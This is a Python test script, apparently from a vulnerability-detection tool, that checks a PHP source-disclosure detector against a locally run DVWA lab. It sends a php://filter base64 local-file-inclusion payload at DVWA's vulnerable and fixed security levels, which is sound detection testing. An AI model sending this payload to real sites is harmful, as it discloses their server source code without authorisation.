"""D-82 / ADR-084: measure the php://filter source-disclosure proof on DVWA.

Proof-level measurement (the proof is not yet wired into the traversal chain --
that is D-63). Drives DVWA's File Inclusion module directly:

- vulnerable pin (``security=low``): a bare ``include($_GET['page'])``, so a
  ``php://filter/convert.base64-encode/resource=<file>`` value is disclosed
  base64-encoded -- ``php_source_proof`` must return True (recall floor = 1);
- fixed pin (``security=impossible``): a strict filename whitelist, so the
  wrapper is rejected -- ``php_source_proof`` must return False (ceiling);
- a benign ``page`` on the vulnerable pin must also return False (ceiling).

Usage (after the README bring-up, which yields a logged-in PHPSESSID):

    python -I probe_php_source.py --base http://localhost:8099 --session <PHPSESSID>

Exit 0 only when recall and ceiling both hold. No third-party host: point it
only at a DVWA instance you run yourself.
"""

from __future__ import annotations

import argparse
import sys
import urllib.parse
import urllib.request

from janissary.detection.lfi_php_source import (
    php_source_proof,
    resource_for,
    source_payload,
)

FI_PATH = "/vulnerabilities/fi/"
BENIGN_PAGE = "include.php"


def _get(base: str, session: str, security: str, page: str) -> str:
    url = base.rstrip("/") + FI_PATH + "?" + urllib.parse.urlencode({"page": page})
    req = urllib.request.Request(url)
    req.add_header("Cookie", f"PHPSESSID={session}; security={security}")
    with urllib.request.urlopen(req, timeout=15) as resp:
        return resp.read().decode("utf-8", errors="replace")


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--base", required=True, help="DVWA base URL you run yourself")
    ap.add_argument("--session", required=True, help="logged-in PHPSESSID")
    args = ap.parse_args(argv)

    resource = resource_for(FI_PATH)  # -> index.php
    payload = source_payload(resource)

    benign = _get(args.base, args.session, "low", BENIGN_PAGE)
    low = _get(args.base, args.session, "low", payload)
    impossible = _get(args.base, args.session, "impossible", payload)

    recall = php_source_proof(low, [benign])
    ceiling_fixed = php_source_proof(impossible)
    ceiling_benign = php_source_proof(benign)

    print(f"recall  (low, with benign baseline): proof={recall}   (want True)")
    print(f"ceiling (impossible):                proof={ceiling_fixed}   (want False)")
    print(f"ceiling (benign page on low):        proof={ceiling_benign}   (want False)")

    ok = recall and not ceiling_fixed and not ceiling_benign
    print("RESULT:", "PASS" if ok else "FAIL")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
